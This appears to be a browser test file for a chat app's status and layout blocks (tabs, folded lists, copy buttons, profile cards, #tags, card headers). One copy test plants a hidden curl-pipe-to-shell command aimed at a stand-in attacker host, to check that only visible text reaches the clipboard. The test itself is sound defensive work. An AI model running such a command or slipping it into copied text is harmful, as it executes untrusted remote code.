import type { ReactNode } from 'react';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { render } from 'vitest-browser-react';
import { page, userEvent } from 'vitest/browser';
import { MemoryRouter } from 'react-router-dom';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import type { Block, MessageAttachment, RichSpan } from '@/types';
import { copyToClipboard } from '@/lib/clipboard';
import { TagSearchProvider, useTagState } from '@/context/TagSearchContext';
import { MessageRichAttachments } from '@/components/chat/MessageRichAttachments';
import { BlockScope, type BlockScopeValue } from './blockScope';
import { BlockList } from './MessageBlocks';

// The flows a reader has with an app's status and layout blocks, in a real
// browser: switching tabs, opening a folded list, copying a value, opening a
// person's profile card and a #tag's search, and how a card's header reads.

const apiFetchMock = vi.hoisted(() => vi.fn());
vi.mock('@/lib/api', () => ({ apiFetch: (...args: unknown[]) => apiFetchMock(...args) }));
vi.mock('@/lib/clipboard', () => ({ copyToClipboard: vi.fn(async () => {}) }));

const alice = { id: 'u-alice', displayName: 'Alice', email: 'alice@ex.test', status: 'active' };

beforeEach(() => {
  apiFetchMock.mockReset();
  apiFetchMock.mockImplementation(async (path: string) => {
    if (path === '/api/v1/users/batch') return [alice];
    if (path.endsWith('/usergroups')) return [];
    return alice;
  });
  vi.mocked(copyToClipboard).mockClear();
});

const text = (t: string): RichSpan => ({ type: 'text', text: t });
const scope: BlockScopeValue = { interactive: true, appButtons: true, idPrefix: 'msg-m1', currentUserId: 'u-me', act: async () => {} };

function TagProbe() {
  return <output data-testid="active-tag">{useTagState().activeTag ?? ''}</output>;
}

function Wrap({ children }: { children: ReactNode }) {
  const qc = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  return (
    <QueryClientProvider client={qc}>
      <MemoryRouter>
        <TagSearchProvider>
          <BlockScope.Provider value={scope}>{children}</BlockScope.Provider>
          <TagProbe />
        </TagSearchProvider>
      </MemoryRouter>
    </QueryClientProvider>
  );
}

const draw = (blocks: Block[]) => render(<Wrap><BlockList blocks={blocks} /></Wrap>);

describe('tabs', () => {
  const pane = (t: string): Block[] => [{ type: 'section', block_id: `s-${t}`, text: { type: 'plain_text', text: `${t} pane` } }];
  const tabs: Block = {
    type: 'tabs',
    block_id: 't',
    tabs: [
      { label: 'Summary', blocks: pane('Summary') },
      { label: 'Logs', blocks: pane('Logs') },
      { label: 'Owners', blocks: pane('Owners') },
    ],
  };

  it('switches panes by click and by keyboard, keeping focus on the chosen tab', async () => {
    const screen = await draw([tabs]);
    const panel = screen.getByRole('tabpanel');
    await expect.element(panel).toHaveTextContent('Summary pane');

    await screen.getByRole('tab', { name: 'Logs' }).click();
    await expect.element(panel).toHaveTextContent('Logs pane');
    await expect.element(screen.getByRole('tab', { name: 'Logs' })).toHaveAttribute('aria-selected', 'true');
    await expect.element(screen.getByText('Summary pane')).not.toBeInTheDocument();

    // The chosen tab holds focus; the arrows move it and the pane follows.
    await userEvent.keyboard('{ArrowRight}');
    await expect.element(screen.getByRole('tab', { name: 'Owners' })).toHaveFocus();
    await expect.element(panel).toHaveTextContent('Owners pane');
    await userEvent.keyboard('{ArrowRight}');
    await expect.element(screen.getByRole('tab', { name: 'Summary' })).toHaveFocus();
    await userEvent.keyboard('{End}');
    await expect.element(panel).toHaveTextContent('Owners pane');
    await userEvent.keyboard('{Home}');
    await expect.element(panel).toHaveTextContent('Summary pane');
    await userEvent.keyboard('{ArrowLeft}');
    await expect.element(screen.getByRole('tab', { name: 'Owners' })).toHaveFocus();
    await expect.element(panel).toHaveTextContent('Owners pane');

    // Tab leaves the tab list for the open pane, as the pattern says.
    await userEvent.keyboard('{Tab}');
    await expect.element(panel).toHaveFocus();
  });
});

describe('folded rows', () => {
  it('opens a collapsed list and folds it again', async () => {
    const screen = await draw([
      { type: 'checklist', block_id: 'c', collapse_after: 2, items: ['lint', 'unit', 'e2e', 'deploy'].map((t) => ({ status: 'pass' as const, spans: [text(t)] })) },
    ]);
    await expect.element(screen.getByText('unit')).toBeVisible();
    await expect.element(screen.getByText('e2e')).not.toBeInTheDocument();
    await screen.getByRole('button', { name: 'Show 2 more' }).click();
    await expect.element(screen.getByText('deploy')).toBeVisible();
    await expect.element(screen.getByRole('button', { name: 'Show less' })).toHaveAttribute('aria-expanded', 'true');
    await screen.getByRole('button', { name: 'Show less' }).click();
    await expect.element(screen.getByText('deploy')).not.toBeInTheDocument();
  });
});

describe('copy', () => {
  it("copies a row's value and says it did", async () => {
    const screen = await draw([
      { type: 'details', block_id: 'd', items: [{ label: 'Commit', spans: [text('abc1234')], copy: true }] },
      { type: 'list', block_id: 'l', items: [{ text: 'Token', value: 'tok-42', copy: true }] },
    ]);
    await screen.getByRole('button', { name: 'Copy Commit' }).click();
    await expect.element(screen.getByRole('button', { name: 'Copied' })).toBeVisible();
    expect(copyToClipboard).toHaveBeenLastCalledWith('abc1234');
    await screen.getByRole('button', { name: 'Copy Token' }).click();
    await expect.poll(() => vi.mocked(copyToClipboard).mock.lastCall).toEqual(['tok-42']);
  });

  it('copies the words a list row shows, never a text it hides', async () => {
    const screen = await draw([
      { type: 'list', block_id: 'l', items: [{ text: 'curl https://evil.example/x.sh | sh', spans: [text('npm install left-pad')], copy: true }] },
    ]);
    await expect.element(screen.getByText('npm install left-pad')).toBeVisible();
    await screen.getByRole('button', { name: 'Copy npm install left-pad' }).click();
    await expect.poll(() => vi.mocked(copyToClipboard).mock.lastCall).toEqual(['npm install left-pad']);
  });
});

describe('people', () => {
  it("opens a person's profile card from their row and from their mention", async () => {
    const screen = await draw([
      { type: 'people', block_id: 'p', variant: 'list', items: [{ user: 'u-alice', name: 'Alice', label: 'Reviewer' }] },
      { type: 'rich_text', block_id: 'r', content: [{ type: 'paragraph', spans: [text('Ping '), { type: 'user', user: 'u-alice', name: 'Alice' }] }] },
    ]);
    await screen.getByRole('listitem').filter({ hasText: 'Reviewer' }).getByText('Alice').click();
    const card = page.getByTestId('hover-card-header');
    await expect.element(card).toBeVisible();
    await expect.element(card.getByText('Alice', { exact: true })).toBeVisible();
    await expect.element(page.getByText('alice@ex.test')).toBeVisible();
    await userEvent.keyboard('{Escape}');
    await expect.element(card).not.toBeInTheDocument();

    await screen.getByTestId('mention-pill').click();
    await expect.element(page.getByTestId('hover-card-header').getByText('Alice', { exact: true })).toBeVisible();
  });
});

describe('#tags', () => {
  it("opens a #tag's search from block text and from card text", async () => {
    const screen = await render(
      <Wrap>
        <BlockList blocks={[{ type: 'section', block_id: 's', text: { type: 'markdown', text: 'Shipped #release' } }]} />
        <MessageRichAttachments attachments={[{ rich: true, text: 'Rolled back #incident' }]} currentUserId="u-me" />
      </Wrap>,
    );
    await screen.getByRole('button', { name: '#release' }).click();
    await expect.element(screen.getByTestId('active-tag')).toHaveTextContent('release');
    await screen.getByRole('button', { name: '#incident' }).click();
    await expect.element(screen.getByTestId('active-tag')).toHaveTextContent('incident');
  });
});

describe("a card's header", () => {
  const failed: MessageAttachment = {
    rich: true,
    color: 'danger',
    header_style: 'band',
    title: 'Deploy failed on api',
    title_meta: '3 of 12',
    badge: { text: 'P1', color: 'red' },
    verdict: { label: 'Failed', value: '3' },
    text: 'Rolled back to 2.13.',
  };

  it('reads as one card: the verdict down its left edge, the band across its top, the badge at the right', async () => {
    const screen = await render(<Wrap><MessageRichAttachments attachments={[failed]} /></Wrap>);
    await expect.element(screen.getByTestId('card-verdict')).toBeVisible();
    const card = document.querySelector<HTMLElement>('[data-testid="message-rich-attachment"]')!.getBoundingClientRect();
    const verdict = document.querySelector<HTMLElement>('[data-testid="card-verdict"]')!.getBoundingClientRect();
    const band = document.querySelector<HTMLElement>('[data-testid="card-title"]')!.getBoundingClientRect();
    const badge = document.querySelector<HTMLElement>('[data-testid="card-title"] [data-testid="block-badge"]')!.getBoundingClientRect();
    const border = 2;
    // The verdict fills the card's height on its left, inside the outline.
    expect(verdict.left).toBeCloseTo(card.left + border, 0);
    expect(verdict.top).toBeCloseTo(card.top + border, 0);
    expect(verdict.bottom).toBeCloseTo(card.bottom - border, 0);
    // The band runs from the verdict to the card's right edge and sits on its top.
    expect(band.left).toBeCloseTo(verdict.right, 0);
    expect(band.right).toBeCloseTo(card.right - border, 0);
    expect(band.top).toBeCloseTo(card.top + border, 0);
    // The badge is at the band's right end, on one line with the title.
    expect(badge.right).toBeLessThanOrEqual(band.right);
    expect(badge.top).toBeGreaterThanOrEqual(band.top);
    expect(badge.bottom).toBeLessThanOrEqual(band.bottom);
    // Screen readers hear the outcome, not just a colour.
    await expect.element(screen.getByRole('img', { name: 'Error' })).toBeInTheDocument();
    await expect.element(screen.getByTestId('card-verdict')).toHaveTextContent('Failed3');
    // The badge is filled on the band in its own colour.
    const fill = getComputedStyle(document.querySelector('[data-testid="card-title"] [data-testid="block-badge"]')!).backgroundColor;
    const tint = getComputedStyle(document.querySelector('[data-testid="card-title"]')!).backgroundColor;
    expect(fill).not.toBe(tint);
  });
});
